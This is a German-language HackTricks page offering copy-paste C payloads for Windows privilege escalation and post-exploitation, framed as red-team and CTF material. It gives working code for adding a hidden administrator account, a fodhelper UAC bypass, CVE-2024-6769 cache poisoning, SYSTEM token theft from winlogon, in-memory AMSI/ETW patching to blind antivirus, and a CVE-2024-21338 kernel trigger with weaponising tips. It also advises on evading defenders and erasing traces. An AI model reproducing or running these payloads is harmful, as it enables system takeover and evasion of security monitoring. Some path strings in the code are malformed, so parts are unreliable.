# Windows-C-Payloads

{{#include ../../banners/hacktricks-training.md}}

Diese Seite enthält **kleine, eigenständige C-Codeausschnitte** , die bei der lokalen Rechteausweitung unter Windows oder nach einer Kompromittierung nützlich sind.  Jeder Payload ist auf **einfaches Kopieren und Einfügen** ausgelegt, benötigt nur die Windows-API bzw. die C-Laufzeitbibliothek und lässt sich mit `i686-w64-mingw32-gcc` (x86) oder `x86_64-w64-mingw32-gcc` (x64) kompilieren.

> ⚠️  Bei diesen Payloads wird vorausgesetzt, dass der Prozess bereits über die mindestens erforderlichen Berechtigungen für die jeweilige Aktion verfügt (z. B. `SeDebugPrivilege`, `SeImpersonatePrivilege` oder einen Kontext mit mittlerer Integrität für eine UAC-Umgehung).  Sie sind für **Red-Team- oder CTF-Szenarien** gedacht, in denen eine Schwachstelle zur Ausführung beliebigen nativen Codes geführt hat.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Lokalen Administratorbenutzer hinzufügen

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC-Umgehung – Registry-Hijacking mit `fodhelper.exe` (mittlere → hohe Integrität)
Wird die vertrauenswürdige Binärdatei **`fodhelper.exe`** ausgeführt, fragt sie den folgenden Registrierungspfad ab, **ohne das Verb `DelegateExecute` zu filtern**.  Indem ein Angreifer seinen Befehl unter diesem Schlüssel platziert, kann er die UAC *umgehen, ohne* eine Datei auf die Festplatte zu schreiben.<sup>[[1]](#references)</sup>

*Von `fodhelper.exe` abgefragter Registrierungspfad*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Ein minimaler PoC, der eine Eingabeaufforderung mit erhöhten Rechten öffnet (`cmd.exe`):

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Getestet mit Windows 10 22H2 und Windows 11 23H2 (Patches vom Juli 2025). Die Umgehung funktioniert weiterhin, da Microsoft die fehlende Integritätsprüfung im `DelegateExecute`-Pfad noch nicht behoben hat.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC-Umgehung – Vergiftung des Aktivierungskontext-Caches (`ctfmon.exe`, CVE-2024-6769)
Die Laufwerksumleitung und die Vergiftung des Aktivierungskontext-Caches funktionieren auch bei gepatchten Windows-10/11-Versionen weiterhin, da `ctfmon.exe` als vertrauenswürdiger UI-Prozess mit hoher Integrität ausgeführt wird und bereitwillig vom impersonierten `C:` des Aufrufers lädt -Laufwerk lädt und beliebige von `CSRSS` zwischengespeicherte DLL-Umleitungen wiederverwendet. Der Angriff läuft folgendermaßen ab: `C:` auf einen vom Angreifer kontrollierten Speicherort umleiten, eine manipulierte `msctf.dll` ablegen, `ctfmon.exe` starten, um hohe Integrität zu erlangen, und dann `CSRSS` auffordern, ein Manifest zwischenzuspeichern, das eine von einer automatisch mit erhöhten Rechten gestarteten Binärdatei verwendete DLL umleitet (z. B. `fodhelper.exe`), sodass beim nächsten Start der Payload übernommen wird – ohne UAC-Abfrage.<sup>[[5]](#references)</sup>

Praktischer Workflow:
1. Eine gefälschte `%SystemRoot%\System32`-Verzeichnisstruktur vorbereiten und die legitime Binärdatei kopieren, die übernommen werden soll (häufig `ctfmon.exe`).
2. Mit `DefineDosDevice(DDD_RAW_TARGET_PATH)` `C:` innerhalb des eigenen Prozesses umleiten und dabei `DDD_NO_BROADCAST_SYSTEM` verwenden, damit die Änderung lokal bleibt.
3. DLL und Manifest in der gefälschten Verzeichnisstruktur ablegen, mit `CreateActCtx/ActivateActCtx` das Manifest in den Aktivierungskontext-Cache einfügen und dann die automatisch mit erhöhten Rechten gestartete Binärdatei starten, damit sie die umgeleitete DLL direkt in den eigenen Shellcode auflöst.
4. Den Cache-Eintrag (`sxstrace ClearCache`) löschen oder nach Abschluss neu starten, um Spuren des Angriffs zu beseitigen.

<details>
<summary>C – Hilfsprogramm zur Vergiftung eines gefälschten Laufwerks und Manifests (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Tipp zum Bereinigen: Nachdem SYSTEM-Rechte erlangt wurden, beim Testen `sxstrace Trace -logfile %TEMP%\sxstrace.etl` und anschließend `sxstrace Parse` ausführen. Wenn der Manifestname im Protokoll erscheint, können Verteidiger ihn ebenfalls sehen – daher bei jedem Durchlauf andere Pfade verwenden.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>SYSTEM-Shell über Token-Duplizierung starten (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Wenn der aktuelle Prozess über **beide** Berechtigungen `SeDebug` und `SeImpersonate` verfügt (typisch für viele Dienstkonten), können Sie das Token von `winlogon.exe` stehlen, duplizieren und einen Prozess mit erhöhten Rechten starten:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Eine ausführlichere Erklärung dazu finden Sie hier:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>AMSI- und ETW-Patch im Arbeitsspeicher (Umgehung von Abwehrmaßnahmen)
Die meisten modernen AV-/EDR-Engines nutzen **AMSI** und **ETW** , um schädliches Verhalten zu untersuchen. Werden beide Schnittstellen frühzeitig im aktuellen Prozess gepatcht, können skriptbasierte Payloads (z. B. PowerShell, JScript) nicht mehr gescannt werden.<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Der obige Patch gilt nur für den jeweiligen Prozess. Wird danach eine neue PowerShell-Instanz gestartet, wird sie ohne AMSI-/ETW-Prüfung ausgeführt.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Kindprozess als Protected Process Light (PPL) erstellen
Fordern Sie beim Erstellen eines Kindprozesses eine PPL-Schutzstufe mit `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL` an. Dies ist eine dokumentierte API und funktioniert nur, wenn das Zielimage für die angeforderte Signaturklasse signiert ist (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Am häufigsten verwendete Stufen:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Überprüfen Sie das Ergebnis im Process Explorer/Process Hacker, indem Sie die Spalte „Protection“ kontrollieren.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Local Service -> Kernel über Smart-Hash in `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` stellt ein Geräteobjekt (`\\.\\AppID`) bereit, dessen Smart-Hash-Wartungs-IOCTL vom Benutzer bereitgestellte Funktionszeiger akzeptiert, wenn der aufrufende Prozess als `LOCAL SERVICE` ausgeführt wird; Lazarus missbraucht dies, um PPL zu deaktivieren und beliebige Treiber zu laden, daher sollten Red Teams für den Einsatz im Labor einen fertigen Trigger bereithalten.<sup>[[6]](#references)</sup>

Hinweise zum Betrieb:
- Sie benötigen weiterhin ein `LOCAL SERVICE`-Token. Stehlen Sie es mit `SeImpersonatePrivilege` von `Schedule` oder `WdiServiceHost` und imitieren Sie anschließend die Identität, bevor Sie auf das Gerät zugreifen, damit die ACL-Prüfungen erfolgreich sind.
- IOCTL `0x22A018` erwartet eine Struktur mit zwei Rückrufzeigern (Längenabfrage + Lesefunktion). Verweisen Sie beide auf Stubs im Benutzermodus, die ein Token-Überschreiben vorbereiten oder Ring-0-Primitiven abbilden. Die Puffer müssen jedoch RWX bleiben, damit KernelPatchGuard nicht mitten in der Angriffskette abstürzt.
- Nach erfolgreicher Ausführung beenden Sie die Identitätsübernahme und geben den Gerätehandle frei. Da Verteidiger jetzt nach unerwarteten Handles für `Device\\AppID` suchen, schließen Sie ihn sofort, sobald Sie die Berechtigungen erlangt haben.

<details>
<summary>C – Grundgerüst für einen Trigger zum Missbrauch des Smart-Hash von `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Minimale Anpassung für einen bewaffneten Build: Ordnen Sie mit `VirtualAlloc` einen RWX-Abschnitt zu, kopieren Sie Ihren Stub zur Token-Duplizierung dorthin, setzen Sie `KernelThunk = section`, und sobald `DeviceIoControl` zurückkehrt, sollten Sie selbst unter PPL SYSTEM sein.

---

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Erster Eintrag: Willkommen und dateilose UAC-Umgehung (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [AMSI-Umgehung durch Patchen des Arbeitsspeichers](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – minimaler PPL-Prozessstarter](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute-Funktion (Win32-Apps) – Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Neue Exploit-Kette ermöglicht die Umgehung der Windows-UAC](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus und das FudModule-Rootkit: Über BYOVD hinaus mit einem Zero-Day-Exploit von Administrator- zu Kernelrechten](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
